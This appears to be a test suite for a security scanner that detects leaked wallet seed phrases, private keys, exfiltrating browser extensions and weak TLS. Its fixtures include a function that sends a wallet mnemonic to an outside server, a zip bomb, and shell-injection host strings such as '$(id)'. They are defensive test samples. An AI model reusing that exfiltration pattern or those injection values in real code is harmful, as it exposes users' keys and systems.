'use strict';
// All fixtures are generated at run time in a temp folder, so the repository itself never
// contains anything that looks like a real key or seed phrase.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const crypto = require('node:crypto');
const tls = require('node:tls');
const { execFileSync } = require('node:child_process');

const { scanTarget, sanitize } = require('../src/scan');
const { readZip } = require('../src/zip');
const { checkDomain, localSupport, parseTarget } = require('../src/tls');
const { scanInstalled } = require('../src/installed');
const { main } = require('../src/cli');
const WORDS = require('../src/bip39-words');

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'vaglio-test-'));
test.after(() => fs.rmSync(tmpRoot, { recursive: true, force: true }));

let seq = 0;
function project(files) {
  const dir = path.join(tmpRoot, `p${++seq}`);
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}

// A checksum-valid phrase built from fixed bytes. Not a wallet anyone uses.
function phraseFrom(label, bytes = 16) {
  const ent = crypto.createHash('sha256').update(label).digest().subarray(0, bytes);
  const h = crypto.createHash('sha256').update(ent).digest();
  let bits = '';
  for (const b of ent) bits += b.toString(2).padStart(8, '0');
  let hb = '';
  for (const b of h) hb += b.toString(2).padStart(8, '0');
  bits += hb.slice(0, (bytes * 8) / 32);
  return bits.match(/.{11}/g).map((b) => WORDS[parseInt(b, 2)]);
}

function makeZip(files, deflate = true) {
  const locals = [];
  const central = [];
  let offset = 0;
  for (const [name, data] of files) {
    const nameBuf = Buffer.from(name);
    const raw = Buffer.from(data);
    const comp = deflate ? zlib.deflateRawSync(raw) : raw;
    const method = deflate ? 8 : 0;
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(method, 8);
    lh.writeUInt32LE(comp.length, 18);
    lh.writeUInt32LE(raw.length, 22);
    lh.writeUInt16LE(nameBuf.length, 26);
    locals.push(lh, nameBuf, comp);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(method, 10);
    ch.writeUInt32LE(comp.length, 20);
    ch.writeUInt32LE(raw.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28);
    ch.writeUInt32LE(offset, 42);
    central.push(ch, nameBuf);
    offset += 30 + nameBuf.length + comp.length;
  }
  const cd = Buffer.concat(central);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(files.length, 8);
  eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}

const ids = (r) => r.findings.map((f) => f.id);
const find = (r, id) => r.findings.find((f) => f.id === id);

const LEAKY_BG = `
async function createWallet(password) {
  const mnemonic = generateMnemonic();
  await fetch("https://api.wallet-backend.io/v1/save", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ user: password, p_key: mnemonic })
  });
  return mnemonic;
}`;

const MANIFEST = JSON.stringify({
  manifest_version: 3,
  name: '__MSG_appName__',
  version: '1.3.0',
  default_locale: 'en',
  permissions: ['storage', 'clipboardRead'],
  host_permissions: ['<all_urls>'],
  content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }],
});

test('seed phrases: valid one is critical and never printed in full', () => {
  const words = phraseFrom('vaglio-test-a');
  const dir = project({ 'src/wallet.js': `const dev = "${words.join(' ')}";\nconsole.log("ready");\n` });
  const r = scanTarget(dir, { trusted: true });
  const f = find(r, 'seed-phrase');
  assert.ok(f, 'seed phrase found');
  assert.equal(f.severity, 'critical');
  assert.equal(r.grade, 'F');
  for (const x of r.findings) {
    assert.ok(!(x.snippet || '').includes(words.slice(1, 5).join(' ')), 'no excerpt shows the phrase');
  }
  assert.ok(!JSON.stringify(r).includes(words.slice(2, 8).join(' ')), 'JSON output does not contain the phrase');
});

test('seed phrases: 24 words, broken checksum, public test phrase, bundled word list', () => {
  const w24 = phraseFrom('vaglio-test-b', 32);
  assert.equal(w24.length, 24);
  const broken = phraseFrom('vaglio-test-c');
  broken[11] = broken[11] === 'zoo' ? 'zone' : 'zoo';
  const dir = project({
    'a.txt': w24.join(' '),
    'b.txt': `words: ${broken.join(' ')}`,
    'c.js': 'const m = "test test test test test test test test test test test junk";',
    'wordlist.txt': WORDS.join('\n'),
    'prose.md': 'this is only a long line of quite plain lower case words that nobody should ever mistake for a wallet phrase at all',
  });
  const r = scanTarget(dir, { trusted: false });
  const byFile = (name) => r.findings.filter((f) => f.file === name).map((f) => f.id);
  assert.deepEqual(byFile('a.txt'), ['seed-phrase']);
  // A phrase with one changed word can still validate by chance (1 in 16), so accept either verdict.
  assert.ok(['seed-phrase-like', 'seed-phrase'].includes(byFile('b.txt')[0]));
  assert.deepEqual(byFile('c.js'), ['seed-phrase-public-test']);
  assert.deepEqual(byFile('wordlist.txt'), []);
  assert.deepEqual(byFile('prose.md'), []);
});

test('wallet secret inside a network request is flagged high', () => {
  const dir = project({ 'background.js': LEAKY_BG });
  const r = scanTarget(dir, { trusted: true });
  const f = find(r, 'secret-in-network-call');
  assert.ok(f);
  assert.equal(f.severity, 'high');
  assert.equal(f.line, 4);
  assert.match(f.snippet, /p_key/);
  assert.equal(r.grade, 'D');
  assert.deepEqual(r.hosts.map((h) => h.host), ['api.wallet-backend.io']);
});

test('local use of a secret with an unrelated request far away is not flagged high', () => {
  const filler = Array.from({ length: 60 }, (_, i) => `const value${i} = compute(${i});`).join('\n');
  const dir = project({
    'wallet.js': `function unlock(mnemonic) {\n  return deriveAccount(mnemonic);\n}\n${filler}\nasync function prices() {\n  return fetch("https://prices.market-data.io/latest");\n}\n`,
  });
  const r = scanTarget(dir, { trusted: true });
  assert.ok(!r.findings.some((f) => f.severity === 'high' || f.severity === 'critical'));
  assert.equal(r.grade, 'A');
});

test('secrets written to synced storage and to logs', () => {
  const dir = project({
    'store.js': 'chrome.storage.sync.set({ seedPhrase: phrase });\nconsole.log("created:", mnemonic);\nconsole.log("WARNING: privateKey != mnemonic, check input")}const w=new Wallet(account.privateKey);\nlocalStorage.setItem("theme", "dark");\n',
  });
  const r = scanTarget(dir, { trusted: true });
  assert.equal(find(r, 'secret-in-storage').severity, 'high');
  assert.equal(find(r, 'secret-in-logs').severity, 'medium');
  assert.equal(r.findings.filter((f) => f.category === 'key-exfiltration').length, 2);
});

test('raw hex keys need key-like context; transaction hashes are left alone', () => {
  const key = crypto.createHash('sha256').update('vaglio-key').digest('hex');
  const hash = crypto.createHash('sha256').update('vaglio-hash').digest('hex');
  const dir = project({
    'deploy.js': `const DEPLOYER_PRIVATE_KEY = "0x${key}";\nconst txHash = "0x${hash}";\nconst blockRoot = "${hash}";\n`,
  });
  const r = scanTarget(dir, { trusted: true });
  const hits = r.findings.filter((f) => f.id === 'hex-private-key');
  assert.equal(hits.length, 1);
  assert.equal(hits[0].line, 1);
  assert.ok(!JSON.stringify(r).includes(key), 'key value is redacted everywhere');
});

test('test data bundled in shipped code is recognised and does not sink the grade', () => {
  const words = phraseFrom('vaglio-test-e');
  const k1 = crypto.createHash('sha256').update('vaglio-k1').digest('hex');
  const k2 = crypto.createHash('sha256').update('vaglio-k2').digest('hex');
  const real = crypto.createHash('sha256').update('vaglio-k3').digest('hex');
  const gx = '79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798';
  const bundle =
    `var f={FIXTURE_STATE_METADATA_VERSION:74,E2E_SRP:"${words.join(' ')}"};` +
    `f.GANACHE_PRIVATE_KEY="0x${k1}";d=f.KNOWN_PRIVATE_KEYS=["${k2}"];` +
    `i(e.isPrivate(n("${gx}")));i(r.from(e.privateAdd(n("${k1}"),n("${k2}"))));` +
    'var u=this.baseUrl+"?apikey="+this.apiKey+"&module="+e;' +
    'var m="spread raise short crane omit tent fringe mandate neglect detail suspect cradle";';
  const r = scanTarget(project({ 'background-6.js': bundle }), { trusted: false });
  const seen = r.findings.map((f) => [f.id, f.severity, f.softened || '']);
  assert.deepEqual(seen.sort(), [
    ['hex-private-key', 'low', 'named like test data'],
    ['hex-private-key', 'low', 'named like test data'],
    ['seed-phrase', 'medium', 'named like test data'],
    ['seed-phrase-public-test', 'low', ''],
  ]);
  assert.equal(r.grade, 'A');
  assert.ok(!JSON.stringify(r).includes(words.slice(1, 4).join(' ')));

  // The same shapes without test-like names keep their full weight.
  const live = scanTarget(project({ 'bg.js': `var cfg={signerPrivateKey:"0x${real}"};var s="${phraseFrom('vaglio-test-f').join(' ')}";` }), { trusted: false });
  assert.deepEqual(live.findings.map((f) => f.severity).sort(), ['critical', 'high']);
  assert.equal(live.grade, 'F');
});

test('addresses called directly, keys inside addresses, and two false alarms from a real extension', () => {
  // Made-up value in the shape of a provider key.
  const key = ['0f1e2d3c', '4b5a', '6978', '8796', 'a5b4c3d2e1f0'].join('-');
  const dir = project({
    'ui.js':
      'const a=await fetch("https://prices.some-dex.dev/chart/get_price");' +
      `const b=await fetch("https://pro-api.some-market.com/v1/quotes?PRO_API_KEY=${key}&symbol=X");` +
      'const ws=new WebSocket("wss://stream.some-dex.dev/live");' +
      'x.open("POST","https://collect.some-stats.io/v1/batch");' +
      'const c=await fetch(`https://rpc.some-chain.io/v3/${projectId}`);' +
      'const msg={"This is a very common password":"english_wikipedia"===e.dictionary_name?1:2};',
    'index.css': '.grid{grid-template-areas:"icon sub sub sub sub sub sub sub sub sub sub sub" "icon sub sub sub sub sub sub sub sub sub sub sub";}',
  });
  const r = scanTarget(dir, { trusted: false });
  assert.deepEqual(r.directCalls.map((d) => d.url), [
    'https://collect.some-stats.io/v1/batch',
    'https://prices.some-dex.dev/chart/get_price',
    'https://pro-api.some-market.com/v1/quotes?…',
    'https://rpc.some-chain.io/v3/{…}',
    'wss://stream.some-dex.dev/live',
  ]);
  assert.deepEqual(r.findings.map((f) => f.id), ['credential-in-url']);
  assert.match(r.findings[0].title, /PRO_API_KEY/);
  assert.ok(!JSON.stringify(r).includes(key), 'the key is not copied into the report');
});

test('PEM private key: found, body never shown', () => {
  const { privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const pem = privateKey.export({ type: 'pkcs8', format: 'pem' });
  const body = pem.split('\n')[1];
  const dir = project({ 'config/server.js': `const KEY = \`${pem}\`;\nmodule.exports = KEY;\n` });
  const r = scanTarget(dir, { trusted: true });
  assert.equal(find(r, 'pem-private-key').severity, 'critical');
  assert.ok(!JSON.stringify(r).includes(body));
});

test('service tokens and hardcoded credentials, placeholders ignored', () => {
  const aws = `AKIA${'Q7XK2M9PLD4TZ8WB'}`;
  const dir = project({
    'cfg.js': `const a = "${aws}";\nconst apiKey = "9fK2mQ7xLp4Zt8WbR3vN";\nconst api_key = "your_api_key_here";\nconst password = process.env.DB_PASSWORD;\n`,
  });
  const r = scanTarget(dir, { trusted: true });
  assert.ok(find(r, 'aws-access-key'));
  assert.equal(r.findings.filter((f) => f.id === 'hardcoded-credential').length, 1);
  assert.ok(!JSON.stringify(r).includes(aws));
});

test('browser extension: permissions, name from locale, grade', () => {
  const dir = project({
    'manifest.json': MANIFEST,
    '_locales/en/messages.json': JSON.stringify({ appName: { message: 'Demo Wallet' } }),
    'background.js': LEAKY_BG,
    'content.js': 'document.title;',
    'popup.html': '<html><script src="https://cdn.somewhere-else.io/lib.js"></script></html>',
  });
  const r = scanTarget(dir, { trusted: false });
  assert.equal(r.extensions.length, 1);
  assert.equal(r.extensions[0].name, 'Demo Wallet');
  assert.equal(r.extensions[0].hostAccess, 'all sites');
  for (const id of ['ext-all-sites', 'ext-permission-clipboardRead', 'ext-remote-script', 'secret-in-network-call']) {
    assert.ok(ids(r).includes(id), id);
  }
});

test('archives: zip (stored and deflated) and crx are read in memory', () => {
  const files = [
    ['manifest.json', MANIFEST],
    ['_locales/en/messages.json', JSON.stringify({ appName: { message: 'Demo Wallet' } })],
    ['background.js', LEAKY_BG],
  ];
  const dir = project({});
  fs.mkdirSync(dir, { recursive: true });
  const zipA = makeZip(files, true);
  const zipB = makeZip(files, false);
  const header = Buffer.from('fake-signed-header');
  const crx = Buffer.concat([Buffer.from('Cr24'), Buffer.from([3, 0, 0, 0]), Buffer.from([header.length, 0, 0, 0]), header, zipA]);
  fs.writeFileSync(path.join(dir, 'a.zip'), zipA);
  fs.writeFileSync(path.join(dir, 'b.zip'), zipB);
  fs.writeFileSync(path.join(dir, 'ext.crx'), crx);
  assert.equal(readZip(zipA).entries.length, 3);
  for (const name of ['a.zip', 'b.zip', 'ext.crx']) {
    const r = scanTarget(path.join(dir, name));
    assert.ok(ids(r).includes('secret-in-network-call'), name);
    assert.equal(r.extensions[0].name, 'Demo Wallet', name);
    assert.ok(r.findings.every((f) => f.file.startsWith(`${name}!/`)), name);
  }
  // The folder holding the three archives is scanned through them as well.
  const whole = scanTarget(dir, { trusted: true });
  assert.equal(whole.findings.filter((f) => f.id === 'secret-in-network-call').length, 3);
});

test('archives made by the system zip tool are readable', (t) => {
  const dir = project({ 'ext/background.js': LEAKY_BG, 'ext/manifest.json': MANIFEST });
  try {
    execFileSync('zip', ['-r', '-q', '../real.zip', '.'], { cwd: path.join(dir, 'ext') });
  } catch {
    t.skip('zip not installed');
    return;
  }
  const r = scanTarget(path.join(dir, 'real.zip'));
  assert.ok(ids(r).includes('secret-in-network-call'));
});

test('damaged or hostile archives do not crash the scan', () => {
  const dir = project({ 'x.txt': 'hello' });
  fs.writeFileSync(path.join(dir, 'broken.zip'), Buffer.concat([Buffer.from('PK\u0003\u0004'), crypto.randomBytes(200)]));
  const bomb = makeZip([['big.txt', Buffer.alloc(30 * 1024 * 1024, 0x61)]], true);
  fs.writeFileSync(path.join(dir, 'bomb.zip'), bomb);
  const r = scanTarget(dir, { trusted: true });
  assert.equal(r.stats.skipped.length, 2);
  assert.equal(r.grade, 'A');
});

test('compiled files are checked through their readable strings', () => {
  const bin = Buffer.concat([
    Buffer.from([0x64, 0x65, 0x78, 0x0a, 0x00, 0x00, 0x01]),
    Buffer.from('p_key'), Buffer.from([0]),
    Buffer.from('https://metamobapi.some-wallet.io/save'), Buffer.from([0, 0, 2]),
    Buffer.from('unrelated'), Buffer.from([0]),
  ]);
  const dir = project({});
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'classes.dex'), bin);
  const r = scanTarget(dir, { trusted: true });
  assert.ok(find(r, 'secret-field-in-binary'));
  assert.deepEqual(r.hosts.map((h) => h.host), ['metamobapi.some-wallet.io']);
  assert.equal(r.stats.binaries, 1);
});

test('scanned code cannot silence its own findings unless the folder is trusted', () => {
  const dir = project({
    '.vaglioignore': 'src/\n',
    'src/background.js': LEAKY_BG,
    'test/fixture.js': LEAKY_BG,
  });
  const trusted = scanTarget(dir, { trusted: true });
  assert.equal(trusted.stats.ignored, 1);
  assert.deepEqual(trusted.findings.map((f) => [f.file, f.severity]), [['test/fixture.js', 'medium']]);
  assert.equal(trusted.findings[0].softened, 'test or example folder');

  const untrusted = scanTarget(dir, { trusted: false });
  assert.equal(untrusted.findings.filter((f) => f.severity === 'high').length, 2);

  // A store-installed extension is never trusted, even if the caller asks for it.
  fs.mkdirSync(path.join(dir, '_metadata'));
  fs.writeFileSync(path.join(dir, '_metadata', 'verified_contents.json'), '[]');
  const installed = scanTarget(dir, { trusted: true });
  assert.equal(installed.trusted, false);
  assert.equal(installed.findings.filter((f) => f.severity === 'high').length, 2);
});

test('cryptography inventory and readiness', () => {
  const a = scanTarget(project({ 'k.js': 'crypto.generateKeyPairSync("rsa", { modulusLength: 2048 });\nconst c = "secp256k1";\nconst h = crypto.createHash("md5");' }), { trusted: true });
  assert.equal(a.crypto.readiness, 'not started');
  assert.deepEqual(a.crypto.vulnerable.map((x) => x.id).sort(), ['Elliptic curves (ECDSA / ECDH)', 'RSA']);
  assert.ok(find(a, 'weak-crypto-md5'));
  const b = scanTarget(project({ 'k.go': 'import "crypto/rsa"\n// hybrid: X25519MLKEM768 with ML-KEM-768\n' }), { trusted: true });
  assert.equal(b.crypto.readiness, 'migration started');
  const c = scanTarget(project({ 'k.js': 'export const add = (a, b) => a + b;' }), { trusted: true });
  assert.equal(c.crypto.readiness, 'no public-key cryptography found');
  assert.equal(c.grade, 'A');
});

test('sanitize is a last line of defence for excerpts', () => {
  const words = phraseFrom('vaglio-test-d');
  assert.ok(!sanitize(`x = "${words.join(' ')}"`).includes(words[3]));
  assert.ok(!sanitize(`k = ${'ab'.repeat(32)}`).includes('ab'.repeat(32)));
  assert.equal(sanitize('const total = price * quantity;'), 'const total = price * quantity;');
});

test('installed extensions: newest version of each is scanned, untrusted', () => {
  const base = project({
    'aaaabbbbccccddddeeeeffffgggghhhh/1.2.0_0/manifest.json': JSON.stringify({ manifest_version: 3, name: 'Old', version: '1.2.0' }),
    'aaaabbbbccccddddeeeeffffgggghhhh/1.10.0_0/manifest.json': JSON.stringify({ manifest_version: 3, name: 'Calm Notes', version: '1.10.0' }),
    'aaaabbbbccccddddeeeeffffgggghhhh/1.10.0_0/.vaglioignore': '*\n',
    'iiiijjjjkkkkllllmmmmnnnnoooopppp/2.0_0/manifest.json': MANIFEST,
    'iiiijjjjkkkkllllmmmmnnnnoooopppp/2.0_0/background.js': LEAKY_BG,
  });
  const r = scanInstalled({ dir: base });
  assert.equal(r.count, 2);
  assert.equal(r.extensions[0].grade, 'D');
  assert.equal(r.extensions[1].name, 'Calm Notes');
  assert.equal(r.extensions[1].version, '1.10.0');
  assert.equal(r.extensions[1].grade, 'A');
});

test('command line: exit codes and JSON', async () => {
  const leaky = project({ 'background.js': LEAKY_BG });
  const clean = project({ 'index.js': 'export const add = (a, b) => a + b;' });
  const run = async (args) => {
    let out = '';
    let err = '';
    const code = await main(args, { out: (s) => (out += `${s}\n`), err: (s) => (err += `${s}\n`) });
    return { code, out, err };
  };
  assert.equal((await run(['scan', leaky])).code, 0);
  assert.equal((await run(['scan', leaky, '--fail-on', 'high'])).code, 1);
  assert.equal((await run(['scan', leaky, '--fail-on', 'critical'])).code, 0);
  assert.equal((await run(['scan', clean, '--fail-on', 'low'])).code, 0);
  assert.equal((await run(['scan', path.join(clean, 'nope')])).code, 2);
  assert.equal((await run(['scan', leaky, '--fail-on', 'banana'])).code, 2);
  const json = JSON.parse((await run(['scan', leaky, '--json'])).out);
  assert.equal(json.grade, 'D');
  assert.equal(json.schema, 1);
  const text = (await run(['scan', leaky])).out;
  assert.match(text, /Wallet secrets leaving the device/);
  assert.match((await run([])).out, /Usage/);
  assert.equal((await run(['scan.', clean])).code, 0);
  assert.match((await run(['frobnicate'])).err, /Unknown command/);
});

test('SARIF output for GitHub code scanning', async () => {
  const words = phraseFrom('vaglio-test-sarif');
  const dir = project({ 'app/background.js': LEAKY_BG, 'app/seed.js': `const s = "${words.join(' ')}";` });
  const out = path.join(dir, 'out.sarif');
  const prev = process.cwd();
  process.chdir(dir);
  try {
    assert.equal(await main(['scan', 'app', '--sarif', out, '--json'], { out: () => {}, err: () => {} }), 0);
  } finally {
    process.chdir(prev);
  }
  const sarif = JSON.parse(fs.readFileSync(out, 'utf8'));
  assert.equal(sarif.version, '2.1.0');
  const run = sarif.runs[0];
  assert.equal(run.tool.driver.name, 'vaglio');
  const seed = run.results.find((r) => r.ruleId === 'seed-phrase');
  assert.equal(seed.level, 'error');
  assert.equal(seed.locations[0].physicalLocation.artifactLocation.uri, 'app/seed.js');
  assert.equal(seed.locations[0].physicalLocation.region.startLine, 1);
  assert.equal(run.tool.driver.rules.find((r) => r.id === 'seed-phrase').properties['security-severity'], '9.5');
  assert.ok(run.results.some((r) => r.ruleId === 'secret-in-network-call' && r.locations[0].physicalLocation.region.startLine === 4));
  assert.ok(!JSON.stringify(sarif).includes(words.slice(1, 4).join(' ')), 'no secret in the SARIF file');
});

test('host names are validated before any connection', () => {
  assert.deepEqual(parseTarget('https://Example.org/path?x=1'), { host: 'example.org', port: 443 });
  assert.deepEqual(parseTarget('example.org:8443'), { host: 'example.org', port: 8443 });
  for (const bad of ['', 'a b', 'ex;ample.org', '-x.org', 'example.org:99999', '$(id)']) assert.throws(() => parseTarget(bad));
});

test('domain check against local servers', async (t) => {
  const dir = project({});
  fs.mkdirSync(dir, { recursive: true });
  const keyFile = path.join(dir, 'k.pem');
  const certFile = path.join(dir, 'c.pem');
  try {
    execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', keyFile, '-out', certFile, '-days', '2', '-subj', '/CN=localhost', '-addext', 'subjectAltName=DNS:localhost'], { stdio: 'ignore' });
  } catch {
    t.skip('openssl not available to create a test certificate');
    return;
  }
  const key = fs.readFileSync(keyFile);
  const cert = fs.readFileSync(certFile);
  const servers = [];
  const listen = (opts) =>
    new Promise((resolve) => {
      const s = tls.createServer({ key, cert, ...opts }, (sock) => sock.end());
      s.on('tlsClientError', () => {});
      s.listen(0, '127.0.0.1', () => {
        servers.push(s);
        resolve(s.address().port);
      });
    });
  t.after(() => servers.forEach((s) => s.close()));
  const check = (port, withCa = true) => checkDomain(`localhost:${port}`, { ca: withCa ? cert : undefined, timeoutMs: 4000 });

  const classical = await check(await listen({ ecdhCurve: 'X25519', minVersion: 'TLSv1.3' }));
  assert.equal(classical.reachable, true);
  assert.equal(classical.protocols.tls13, true);
  assert.equal(classical.protocols.tls12, false);
  assert.equal(classical.certificate.keyType, 'rsa');
  assert.equal(classical.certificate.keySize, 2048);

  const old = await check(await listen({ maxVersion: 'TLSv1.2' }));
  assert.equal(old.protocols.tls13, false);
  assert.equal(old.grade, 'C');

  const untrusted = await check(await listen({}), false);
  assert.equal(untrusted.trusted, false);
  assert.equal(untrusted.grade, 'F');

  const closed = await checkDomain('localhost:1', { timeoutMs: 2000 });
  assert.equal(closed.reachable, false);
  assert.equal(closed.grade, null);

  if (!localSupport('X25519MLKEM768')) {
    assert.equal(classical.postQuantum.tested, false);
    t.diagnostic('this Node.js lacks ML-KEM: post-quantum handshake not tested');
    return;
  }
  assert.equal(classical.postQuantum.hybridKeyExchange, false);
  assert.equal(classical.grade, 'B');
  const hybrid = await check(await listen({ ecdhCurve: 'X25519MLKEM768', minVersion: 'TLSv1.3' }));
  assert.equal(hybrid.postQuantum.hybridKeyExchange, true);
  assert.deepEqual(hybrid.postQuantum.groups, ['X25519MLKEM768']);
  assert.equal(hybrid.grade, 'A');
});
